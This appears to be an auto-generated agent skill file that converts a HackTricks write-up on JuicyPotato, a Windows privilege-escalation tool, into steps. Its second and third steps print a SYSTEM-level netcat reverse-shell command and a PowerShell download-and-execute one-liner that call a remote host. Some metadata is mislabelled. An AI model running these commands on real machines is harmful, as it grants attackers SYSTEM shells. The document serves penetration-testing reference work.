---
id: challenge-juicypotato-d3bd85
name: JuicyPotato
description: From juicy-potato Readme: RottenPotatoNG and its variants leverages the privilege escalation chain based on BITS.aspx) service having the MiTM listener on 127.0.0.1:6666 and when you have SeImpersonate or SeAssignPrimaryToken privileges. During a Windows build review we found a setup where BITS was intentionally disabled and port 6666 was taken. We decided to weaponize RottenPotatoNG: Say hello to Juicy Potato. For the theory, see Rotten Potato - Privilege Escalation from Service Accounts to SYSTEM and follow the chain of links and references. We discovered that, other than BITS there are a se
category: web
triggers: [juicypotato, path_traversal, unknown]
tools: [netcat]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-007be633c5d0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# JuicyPotato

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-007be633c5d0.json` (`TECH-0A0C7783AE199828`)
**Source validation:** `imported`

## When to use

- JuicyPotato
- path_traversal
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: T:\>JuicyPotato.exe JuicyPotato v0.1 Mandatory args: -t createprocess call: CreateProcessWithTokenW, CreateProcessAsUser, try both -p : program to launch -l : COM server listen port Optional args: -m : COM server listen address (default 127.0.0.1) -a : command line argument to pass to program (default NULL) -k : RPC server ip address (default 127.0.0.1) -n : RPC server listen port (default 135)

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe {target_ip} 443" -t * Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337 ...... [+] authresult 0 {4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM [+] CreateProcessWithTokenW OK c:\Users\Public>

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: .\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://{target_ip}:8080/ipst.ps1')" -t *

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
